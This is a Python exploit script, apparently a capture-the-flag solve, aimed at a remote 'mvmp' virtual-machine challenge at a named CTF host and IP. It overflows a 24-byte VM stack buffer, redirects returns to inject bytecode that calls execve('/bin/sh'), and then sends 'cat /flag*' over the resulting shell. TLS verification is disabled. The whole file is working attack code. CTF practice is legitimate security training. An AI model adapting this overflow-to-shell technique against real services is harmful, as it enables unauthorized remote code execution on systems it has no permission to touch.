#!/usr/bin/env python3
# mvmp 远程打靶 —— 宿主机直连（标准库），vm 栈溢出注入 execve vmcode
import socket, ssl, time, struct, sys

host = "vpyy6hmanzxnkeoahobqyf5hu4.env.ctf2.wetolink.com"
ip = "117.21.200.176"
port = 9997

DEST = 0x200
BINSH = 0x216

def p32(x): return struct.pack("<I", x & 0xffffffff)

# injected vmcode: mov r0,&"/bin/sh"; mov r1,0; mov r2,0; syscall 59
vm  = b'\x0f\x00' + p32(BINSH)
vm += b'\x0f\x01' + p32(0)
vm += b'\x0f\x02' + p32(0)
vm += b'\xd0\x00\x00\x3b'
vm += b'/bin/sh\x00'

# stage 1: overflow 24-byte vm stack buffer
payload1  = b'A' * 24
payload1 += p32(0xbb)          # get_name ret -> read wrapper
payload1 += p32(DEST)          # read-wrapper ret -> injected code
payload1 += p32(0)             # fd
payload1 += p32(DEST)          # read dest
payload1 += p32(len(vm))       # read count
payload1 += b'B' * (60 - len(payload1))
assert len(payload1) == 60

ctx = ssl.create_default_context()
ctx.check_hostname = False
ctx.verify_mode = ssl.CERT_NONE
s = ctx.wrap_socket(socket.create_connection((ip, port), timeout=15), server_hostname=host)
s.settimeout(5)

def recvuntil(marker, timeout=8):
    data = b""
    s.settimeout(timeout)
    while not data.endswith(marker):
        try:
            d = s.recv(1)
        except Exception:
            break
        if not d:
            break
        data += d
    return data

recvuntil(b"What's your name?\n")
s.sendall(payload1)
recvuntil(b"hello ")
s.sendall(vm)                    # stage 2: inject execve vmcode
time.sleep(0.5)
s.sendall(b"cat /flag* 2>&1; echo DONE\n")
time.sleep(1)
out = b""
s.settimeout(2)
try:
    while True:
        d = s.recv(4096)
        if not d:
            break
        out += d
except Exception:
    pass
sys.stdout.buffer.write(b"=== OUTPUT ===\n" + out + b"\n")
s.close()
